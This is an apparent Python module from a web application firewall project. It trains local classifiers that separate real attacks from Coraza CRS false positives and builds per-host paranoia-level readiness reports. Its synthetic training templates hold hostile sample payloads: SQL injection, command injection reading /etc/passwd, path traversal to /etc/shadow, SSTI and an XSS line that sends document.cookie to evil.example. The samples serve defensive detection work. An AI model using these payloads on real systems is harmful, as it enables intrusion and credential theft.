"""Local CPU trainers for Engine 1 (CRS Disambiguator) + Coraza PL2 Shadow Readiness."""

from __future__ import annotations

import random
from collections import Counter, defaultdict
from pathlib import Path
from typing import Any

import numpy as np

from mtawaf.engines.crs_abuse import BurstAbuseTracker, CrsDisambiguator, PureNumpyBooster, RouteBaselineStore
from mtawaf.engines.payload_ml import PayloadMlEngine, PureNumpyCharPayloadModel
from mtawaf.normalizer import extract_payload_leaves, normalize_route
from mtawaf.schema import CorazaSignal, GeoInfo, RequestEvent


def _roc_auc_numpy(y_true: np.ndarray, scores: np.ndarray) -> float:
    """Exact Mann-Whitney U ROC-AUC in pure NumPy (zero sklearn dependency)."""
    pos = scores[y_true == 1]
    neg = scores[y_true == 0]
    if len(pos) == 0 or len(neg) == 0:
        return 0.5
    # Vectorized pairwise comparison with 0.5 for ties
    diff = pos[:, None] - neg[None, :]
    return float(((diff > 0).sum() + 0.5 * (diff == 0).sum()) / (len(pos) * len(neg)))


def _recall_at_fpr_numpy(y_true: np.ndarray, scores: np.ndarray, target_fpr: float = 0.001) -> float:
    neg = np.sort(scores[y_true == 0])
    pos = scores[y_true == 1]
    if len(neg) == 0 or len(pos) == 0:
        return 0.0
    thr = float(np.quantile(neg, max(0.0, min(1.0, 1.0 - target_fpr))))
    return float((pos >= thr).mean())


def train_local_models(
    train_events: list[RequestEvent],
    route_baselines: RouteBaselineStore,
) -> tuple[CrsDisambiguator, PureNumpyCharPayloadModel]:
    """Train Engine 3 (char payload model) and Engine 1 (CRS booster) on labeled training events."""
    # 1. Train Engine 3 on extracted leaves from labeled events
    texts: list[str] = []
    labels: list[int] = []
    for ev in train_events:
        if ev.label not in {"benign", "attack"}:
            continue
        is_payload_atk = ev.label == "attack" and ev.attack_type in {"l7_bypass", "l7_pl1", "sqli", "xss", "ssti", "cmdi", "lfi"}
        leaves = extract_payload_leaves(ev, max_leaves=8)
        for zone, val in leaves:
            if "User-Agent" in zone and len(val) < 80:
                continue
            texts.append(val)
            labels.append(1 if is_payload_atk else 0)

    payload_model = PureNumpyCharPayloadModel(hash_dim=512)
    if texts and any(labels) and not all(labels):
        payload_model.fit(texts, labels, epochs=220, lr=0.5, l2=1e-3)

    # 2. Train Engine 1 (CRS Disambiguator) on events that triggered Coraza
    crs_disambig = CrsDisambiguator(route_baselines=route_baselines)
    payload_eng = PayloadMlEngine({"enabled": True}, model=payload_model) if texts else None
    x_rows: list[np.ndarray] = []
    y_rows: list[int] = []
    for ev in train_events:
        if not ev.coraza.matched_rules and ev.coraza.total_score == 0:
            continue
        p_sc = payload_eng.score(ev)[0] if payload_eng is not None else 0.0
        feats = crs_disambig.extract_features(ev, payload_ml_score=p_sc)
        x_rows.append(feats)
        y_rows.append(1 if ev.label == "attack" else 0)

    if x_rows and any(y_rows) and not all(y_rows):
        booster = PureNumpyBooster(n_estimators=60, learning_rate=0.18)
        booster.fit(np.stack(x_rows, axis=0), np.asarray(y_rows, dtype=np.float64))
        crs_disambig.booster = booster

    return crs_disambig, payload_model


def _generate_synthetic_pl2_crs_events(seed: int = 42) -> list[RequestEvent]:
    """Generate synthetic PL1-PL4 CRS events (hard-negative regular/cold-start FPs vs real exploits)."""
    rng = random.Random(seed)
    out: list[RequestEvent] = []

    benign_templates: list[tuple[str, str, str, list[tuple[int, str]], list[int], list[str], int]] = [
        ("/dashboard/view", "javax.faces.ViewState=H4sIAAAAAAAA", "appForm:manageUsers:section=./views/dashboard.xhtml", [(941130, "ARGS:section")], [2], ["attack-xss"], 5),
        ("/api/session", "sessionid=A1B2C3D4E5F60718293A4B5C6D7E8F90&action=list", "", [(943110, "ARGS:sessionid")], [1, 2], ["attack-fixation"], 5),
        ("/docs/sql-guide", "q=SELECT+examples+and+prepared+statements+for+users", "", [(942100, "ARGS:q"), (942430, "ARGS:q")], [1, 2], ["attack-sqli"], 5),
        ("/api/v2/auth", "", "grant_type=password&username=alice&password=P@ss!word(2026)", [(942440, "ARGS:password")], [2], ["attack-sqli"], 4),
        ("/javax.faces.resource/CaseNumbersDialog.js.jsf", "ln=javascript&v=1_10", "", [(920230, "ARGS:v")], [2], ["attack-protocol"], 4),
        ("/api/v2/notes", "", '{"note":"O\'Connor & Müller reviewed 1=1 ratio in review"}', [(942430, "REQUEST_BODY")], [2, 3], ["attack-sqli"], 5),
        ("/api/v1/auth", "", "username=alice&grant_type=password", [(920180, "REQUEST_PROTOCOL")], [1], ["attack-protocol"], 3),
        ("/api/v1/upload", "", "title=report", [(920420, "REQUEST_HEADERS:Content-Type")], [1], ["attack-protocol"], 3),
        ("/api/v1/config", "", '{"services":[{"name":"api","retries":3,"timeout_ms":5000}]}', [(932235, "ARGS_NAMES:json.services.0.retries"), (942430, "ARGS_NAMES:json.services.0.timeout_ms")], [2], ["attack-sqli", "attack-rce"], 10),
        ("/graphql", "", '{"query":"query GetUser($id: ID!) { user(id: $id) { id displayName email } }","variables":{"id":"u-42"}}', [(942100, "ARGS:json.query"), (942440, "ARGS:json.query")], [1, 2], ["attack-sqli"], 8),
        ("/cms/articles", "", '<article class="post"><h2>Release Notes</h2><p>Updated parser and improved latency.</p></article>', [(941100, "ARGS:content"), (941160, "ARGS:content")], [1, 2], ["attack-xss"], 8),
        ("/docs/guide", "", "Use parameterized queries:\n```sql\nSELECT name FROM accounts WHERE id = ?\n```\nAvoid string concatenation.", [(942100, "ARGS:body"), (942190, "ARGS:body")], [1, 2], ["attack-sqli"], 10),
        ("/api/v1/rules", "", '{"pattern":"^[a-z0-9._%+-]+@[a-z0-9.-]+\\\\.[a-z]{2,}$"}', [(942430, "ARGS:json.pattern"), (942440, "ARGS:json.pattern")], [2], ["attack-sqli"], 9),
    ]

    attack_templates: list[tuple[str, str, str, list[tuple[int, str]], list[int], list[str], str]] = [
        ("/search", "q=1'/**/UNION/**/SELECT/**/1,username,password/**/FROM/**/users--", "", [(942100, "ARGS:q"), (942200, "ARGS:q")], [1, 2], ["attack-sqli"], "l7_bypass"),
        ("/api/v2/items", "filter=1' AND SLEEP(5)--", "", [(942190, "ARGS:filter"), (942430, "ARGS:filter")], [2], ["attack-sqli"], "l7_bypass"),
        ("/profile", "bio=<svg/onload=fetch('//evil.example/?c='+document.cookie)>", "", [(941160, "ARGS:bio"), (941310, "ARGS:bio")], [2], ["attack-xss"], "l7_bypass"),
        ("/render", "tpl={{7*7}}{{self.__class__.__mro__}}", "", [(934100, "ARGS:tpl")], [2, 3], ["attack-injection-php"], "l7_bypass"),
        ("/admin/exec", "cmd=;cat+/etc/passwd", "", [(932100, "ARGS:cmd"), (930120, "ARGS:cmd")], [1, 2], ["attack-rce", "attack-lfi"], "l7_bypass"),
        ("/download", "file=....//....//etc/shadow", "", [(930100, "ARGS:file"), (930110, "ARGS:file")], [1, 2], ["attack-lfi"], "l7_bypass"),
        ("/api/v1/orders", "", '{"__proto__":{"isAdmin":true}}', [(920180, "REQUEST_PROTOCOL"), (920420, "REQUEST_HEADERS:Content-Type")], [1], ["attack-protocol"], "protocol_abuse"),
        ("/.env", "", "", [(920350, "REQUEST_HEADERS:Host"), (920280, "REQUEST_HEADERS:Host")], [1], ["attack-protocol"], "protocol_abuse"),
    ]

    for i in range(400):
        path, query, body, rules, pls, tags, base_sc = benign_templates[i % len(benign_templates)]
        score = base_sc + rng.randint(0, 1)
        # Include 40% cold-start legitimate 'other' clients so GBDT doesn't shortcut on client_kind=='other'
        if i % 5 < 2:
            ck = "other"
        elif i % 5 == 4:
            ck = "internal"
        else:
            ck = "regular"
        out.append(
            RequestEvent(
                ts=1700000000.0 + i,
                client_ip=f"198.51.100.{(i % 20) + 1}",
                client_kind=ck,
                host=f"app{(i % 3) + 1}.example.org",
                method="POST" if (body or path.endswith("/auth")) else "GET",
                path=path,
                query=query,
                body=body,
                status=200,
                geo=GeoInfo(country="US", asn=64500, is_vpn_or_dc=False),
                coraza=CorazaSignal(
                    total_score=score,
                    blocked=False,
                    matched_rules=rules,
                    tags=tags,
                    paranoia_levels=pls,
                    matched_vars=[r[1] for r in rules],
                ),
                label="benign",
                attack_type=None,
            )
        )

    for i in range(400):
        path, query, body, rules, pls, tags, atype = attack_templates[i % len(attack_templates)]
        score = (6 + len(rules) * 2) if atype == "protocol_abuse" else (5 + len(rules) * 3 + rng.randint(0, 4))
        # Include 15% compromised 'regular' clients on real injection attacks
        ck = "regular" if (atype != "protocol_abuse" and i % 7 == 0) else "other"
        st = 403 if (atype == "protocol_abuse" or i % 4 == 0) else 200
        out.append(
            RequestEvent(
                ts=1700001000.0 + i,
                client_ip=f"203.0.113.{(i % 30) + 1}",
                client_kind=ck,
                host=f"app{(i % 3) + 1}.example.org",
                method="POST" if body else "GET",
                path=path,
                query=query,
                body=body,
                status=st,
                geo=GeoInfo(country="NL", asn=49981, is_vpn_or_dc=True),
                coraza=CorazaSignal(
                    total_score=score,
                    blocked=False,
                    matched_rules=rules,
                    tags=tags,
                    paranoia_levels=pls,
                    matched_vars=[r[1] for r in rules],
                ),
                label="attack",
                attack_type=atype,
            )
        )

    return out


def build_pl2_readiness_report(
    events: list[RequestEvent],
    disambig: CrsDisambiguator,
    payload_engine: PayloadMlEngine | None = None,
) -> dict[str, Any]:
    """Evaluate per-host readiness for Coraza PL2 shadow mode and suggest narrow exceptions."""
    host_stats: dict[str, dict[str, int]] = defaultdict(
        lambda: {
            "regular_internal_crs_hits": 0,
            "regular_internal_flagged_after_mtawaf": 0,
            "other_crs_hits": 0,
            "other_detected_after_mtawaf": 0,
            "pl2_plus_hits": 0,
        }
    )
    fp_candidates: Counter[tuple[str, str, int, str]] = Counter()

    for ev in events:
        c = ev.coraza
        if not c.matched_rules and c.total_score == 0 and not c.blocked:
            continue
        hs = host_stats[ev.host or "unknown"]
        if c.max_paranoia >= 2:
            hs["pl2_plus_hits"] += 1

        p_score = payload_engine.score(ev)[0] if payload_engine is not None else 0.0
        crs_prob, _ = disambig.score(ev, payload_ml_score=p_score)
        flagged = crs_prob >= 0.40

        if ev.client_kind in {"regular", "internal"}:
            hs["regular_internal_crs_hits"] += 1
            if flagged and not (c.blocked or c.listed_block):
                hs["regular_internal_flagged_after_mtawaf"] += 1
            if not (c.blocked or c.listed_block):
                route = ev.route_template or normalize_route(ev.path)[0]
                for idx, (rid, _) in enumerate(c.matched_rules):
                    var = c.matched_vars[idx] if idx < len(c.matched_vars) else "ARGS"
                    fp_candidates[(ev.host or "unknown", route, rid, var)] += 1
        else:
            hs["other_crs_hits"] += 1
            if flagged:
                hs["other_detected_after_mtawaf"] += 1

    hosts_out: dict[str, dict[str, Any]] = {}
    for host, st in sorted(host_stats.items()):
        ready = st["regular_internal_flagged_after_mtawaf"] == 0
        hosts_out[host] = {
            **st,
            "status": "READY_FOR_PL2_SHADOW" if ready else "NEEDS_TUNING",
        }

    suggestions: list[dict[str, Any]] = []
    rule_id_seq = 10900
    for (host, route, rid, var), cnt in fp_candidates.most_common(12):
        if cnt < 2:
            continue
        rule_id_seq += 1
        prefix = route.split("{", 1)[0].rstrip("/") or "/"
        suggestions.append(
            {
                "host": host,
                "route": route,
                "rule_id": rid,
                "target": var,
                "count": cnt,
                "secrule": (
                    f'SecRule REQUEST_URI "@beginsWith {prefix}" '
                    f'"id:{rule_id_seq},phase:1,pass,nolog,ctl:ruleRemoveTargetById={rid};{var}"'
                ),
            }
        )

    return {
        "hosts": hosts_out,
        "suggested_exceptions": suggestions,
        "coraza_shadow_snippet": (
            "SecAction \"id:900000,phase:1,pass,nolog,setvar:tx.blocking_paranoia_level=1\"\n"
            "SecAction \"id:900001,phase:1,pass,nolog,setvar:tx.detection_paranoia_level=2\""
        ),
    }


def train_crs_gbdt_local(
    events: list[RequestEvent],
    out_dir: Path,
    *,
    payload_model_path: str | None = None,
    seed: int = 42,
    include_synthetic_pl2: bool = True,
    verbose: bool = True,
) -> dict[str, Any]:
    """Train Engine 1 GBDT (PureNumpyBooster) + anonymized RouteBaselineStore 100% locally."""
    rb = RouteBaselineStore()
    id_windows: dict[tuple[str, str, str], set[str]] = {}
    for ev in events:
        if not ev.route_template:
            ev.route_template, ev.extracted_resource_id = normalize_route(ev.path)
        if ev.client_kind in {"internal", "regular"} and ev.status < 400 and not (ev.coraza.blocked or ev.coraza.listed_block):
            rb.observe_benign(ev)
            if ev.extracted_resource_id:
                id_windows.setdefault((ev.entity_key, ev.host.lower(), ev.route_template), set()).add(ev.extracted_resource_id)
    for (_, host, route), ids in id_windows.items():
        rb.observe_actor_route_ids(host, route, len(ids))

    payload_engine = PayloadMlEngine({"onnx_model_path": payload_model_path}) if payload_model_path else None
    disambig = CrsDisambiguator(route_baselines=rb)

    # Build labeled CRS training rows from local traffic + synthetic PL2-PL4 corpus
    bt = BurstAbuseTracker()
    labeled_rows: list[tuple[RequestEvent, float, int, float]] = []
    for ev in events:
        r_4xx, r_crs = bt.peek_stats(ev.client_ip, ev.ts)
        bt.score_and_update(ev)
        c = ev.coraza
        if not c.matched_rules and c.total_score == 0 and not c.blocked:
            continue
        p_sc = payload_engine.score(ev)[0] if payload_engine is not None else 0.0
        if ev.label in {"benign", "attack"}:
            labeled_rows.append((ev, r_4xx, r_crs, p_sc))
            continue
        if ev.client_kind in {"regular", "internal"} and not (c.blocked or c.listed_block):
            if p_sc < 0.25 and ev.status < 400:
                ev.label = "benign"
                labeled_rows.append((ev, r_4xx, r_crs, p_sc))
        elif ev.client_kind == "other":
            if c.blocked or c.listed_block or c.total_score >= 8 or p_sc >= 0.40:
                ev.label = "attack"
                labeled_rows.append((ev, r_4xx, r_crs, p_sc))
            elif (
                c.total_score < 5
                and 200 <= ev.status < 300
                and p_sc < 0.25
                and c.matched_rules
                and all(920000 <= rid < 930000 for rid, _ in c.matched_rules)
                and not (ev.geo is not None and ev.geo.is_vpn_or_dc)
                and r_4xx < 0.10
            ):
                ev.label = "benign"
                labeled_rows.append((ev, r_4xx, r_crs, p_sc))

    if include_synthetic_pl2:
        for ev in _generate_synthetic_pl2_crs_events(seed=seed):
            p_sc = payload_engine.score(ev)[0] if payload_engine is not None else (
                0.0 if ev.label == "benign" else (0.05 if ev.attack_type == "protocol_abuse" else 0.85)
            )
            r_4xx = 0.60 if ev.attack_type == "protocol_abuse" else 0.0
            r_crs = 4 if ev.label == "attack" else 0
            labeled_rows.append((ev, r_4xx, r_crs, p_sc))

    x_list = [
        disambig.extract_features(ev, recent_4xx_rate=r_4xx, recent_crs_hits=r_crs, payload_ml_score=p_sc)
        for ev, r_4xx, r_crs, p_sc in labeled_rows
    ]
    y_list = [1 if ev.label == "attack" else 0 for ev, _, _, _ in labeled_rows]
    if not x_list or not any(y_list) or all(y_list):
        raise ValueError("Need both benign and attack CRS events to train Engine 1 GBDT")

    x_arr = np.stack(x_list, axis=0)
    y_arr = np.asarray(y_list, dtype=np.float64)

    # Stratified 80/20 split
    rng = np.random.default_rng(seed)
    pos_idx = np.where(y_arr == 1)[0]
    neg_idx = np.where(y_arr == 0)[0]
    rng.shuffle(pos_idx)
    rng.shuffle(neg_idx)
    n_pos_val = max(1, int(len(pos_idx) * 0.2))
    n_neg_val = max(1, int(len(neg_idx) * 0.2))
    val_idx = np.concatenate([pos_idx[:n_pos_val], neg_idx[:n_neg_val]])
    tr_idx = np.concatenate([pos_idx[n_pos_val:], neg_idx[n_neg_val:]])

    booster = PureNumpyBooster(n_estimators=80, learning_rate=0.15)
    booster.fit(x_arr[tr_idx], y_arr[tr_idx])
    disambig.booster = booster

    val_probs = booster.predict_proba(x_arr[val_idx])
    val_auc = _roc_auc_numpy(y_arr[val_idx], val_probs)
    val_rec_01 = _recall_at_fpr_numpy(y_arr[val_idx], val_probs, target_fpr=0.001)
    pl2_fp_suppression = float((val_probs[y_arr[val_idx] == 0] < 0.40).mean())

    pl2_readiness = build_pl2_readiness_report(events, disambig, payload_engine=payload_engine)

    report: dict[str, Any] = {
        "schema_version": "mtawaf.crs_gbdt.v1",
        "feature_dim": CrsDisambiguator.FEATURE_DIM,
        "total_input_events": len(events),
        "learned_routes": len(rb._routes),
        "train_crs_rows": int(len(tr_idx)),
        "val_crs_rows": int(len(val_idx)),
        "val_roc_auc": round(val_auc, 5),
        "val_recall_at_0_1pct_fpr": round(val_rec_01, 4),
        "val_benign_suppression_rate": round(pl2_fp_suppression, 4),
        "pl2_readiness": pl2_readiness,
    }
    disambig.save_bundle(out_dir, manifest=report)
    return report


def format_crs_training_report(report: dict[str, Any]) -> str:
    lines = [
        "\n=== mtawaf Local Engine 1 GBDT & PL2 Shadow Readiness ===",
        f"Routes learned (anonymized): {report['learned_routes']} | Train/Val CRS rows: {report['train_crs_rows']}/{report['val_crs_rows']}",
        f"Validation ROC-AUC: {report['val_roc_auc']:.5f} | Recall@0.1%FPR: {report['val_recall_at_0_1pct_fpr']*100:.2f}% | Benign FP Suppression: {report['val_benign_suppression_rate']*100:.2f}%",
        "\nPer-Host Coraza PL2 Shadow Readiness:",
    ]
    pl2 = report.get("pl2_readiness", {})
    hosts = pl2.get("hosts", {})
    for host, st in list(hosts.items())[:20]:
        lines.append(
            f"  - {host:36s} [{st['status']}] reg_hits={st['regular_internal_crs_hits']} "
            f"reg_flagged_after_mtawaf={st['regular_internal_flagged_after_mtawaf']} other_det={st['other_detected_after_mtawaf']}/{st['other_crs_hits']}"
        )
    sugg = pl2.get("suggested_exceptions", [])
    if sugg:
        lines.append("\nSuggested Narrow Coraza Exceptions (for repeated regular/internal hits):")
        for s in sugg[:8]:
            lines.append(f"  - x{s['count']:<4d} {s['host']}{s['route']} (rule {s['rule_id']} on {s['target']})")
            lines.append(f"    {s['secrule']}")
    lines.append("\nCoraza DetectionOnly PL2 Shadow Config:")
    for ln in pl2.get("coraza_shadow_snippet", "").splitlines():
        lines.append(f"  {ln}")
    return "\n".join(lines)
